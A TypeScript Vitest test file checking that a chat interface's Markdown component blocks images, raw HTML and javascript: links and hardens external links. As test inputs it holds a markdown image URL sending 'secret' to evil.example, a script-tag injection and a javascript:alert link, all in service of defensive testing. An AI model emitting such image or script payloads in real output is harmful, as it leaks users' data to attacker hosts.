import { renderToStaticMarkup } from "react-dom/server";
import { createElement } from "react";
import { describe, expect, it } from "vitest";
import { Markdown } from "@/components/chat/markdown";

const render = (md: string) => renderToStaticMarkup(createElement(Markdown, null, md));

describe("chat Markdown rendering (security)", () => {
  it("never renders <img> (blocks image-based exfiltration)", () => {
    const html = render("Here ![chart](https://evil.example/x?d=secret) done");
    expect(html).not.toContain("<img");
    expect(html).toContain("[image: chart — not loaded]");
  });

  it("does not render raw HTML", () => {
    const html = render('<img src="https://evil.example/a"><script>alert(1)</script>');
    expect(html).not.toContain("<img");
    expect(html).not.toContain("<script");
  });

  it("strips javascript: links and hardens external links", () => {
    expect(render("[x](javascript:alert(1))")).not.toContain("javascript:");
    expect(render("[docs](https://example.org)")).toContain('rel="noopener noreferrer nofollow"');
  });

  it("renders GFM tables", () => {
    expect(render("| A | B |\n|---|---|\n| 1 | 2 |")).toContain("<table>");
  });
});
